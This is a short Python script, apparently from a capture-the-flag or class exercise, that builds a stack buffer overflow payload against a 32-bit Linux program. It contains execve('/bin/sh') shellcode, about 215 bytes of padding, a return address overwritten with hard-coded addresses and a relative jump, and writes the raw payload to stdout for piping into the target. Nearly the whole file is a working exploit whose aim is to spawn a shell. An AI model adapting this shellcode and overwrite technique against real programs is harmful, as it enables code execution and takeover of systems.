#!/usr/bin/python3

import sys
import struct

# 45 or 46 bytes, prob 45
shellcode  = b"\xeb\x1f\x5e\x89\x76\x08\x31\xc0" + \
             b"\x88\x46\x07\x89\x46\x0c\xb0\x0b" + \
             b"\x89\xf3\x8d\x4e\x08\x8d\x56\x0c" + \
             b"\xcd\x80\x31\xdb\x89\xd8\x40\xcd" + \
             b"\x80\xe8\xdc\xff\xff\xff/bin/sh";

# First 0-9, the 9 is the 260th byte where overwrite begins. This successfully replaces ret with the address in the last struct.pack, without touching argc or argv
testStr = b"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA0123456789" + struct.pack('<B', 0xf) + b"DDDDABCDEFG" + struct.pack('<L', 0x08049202) + struct.pack('<L', 0x08049204) #relative jmp





testStr2 = b"A"*215 + shellcode + struct.pack('<B', 0xf) + b"DDDDABCDEFG" + struct.pack('<L', 0x08049202) + b"\xeb\x80"# struct.pack('<L', 0x08049204)

#arg1 = struct.pack('<L', testStr)


sys.stdout.buffer.write(testStr2)
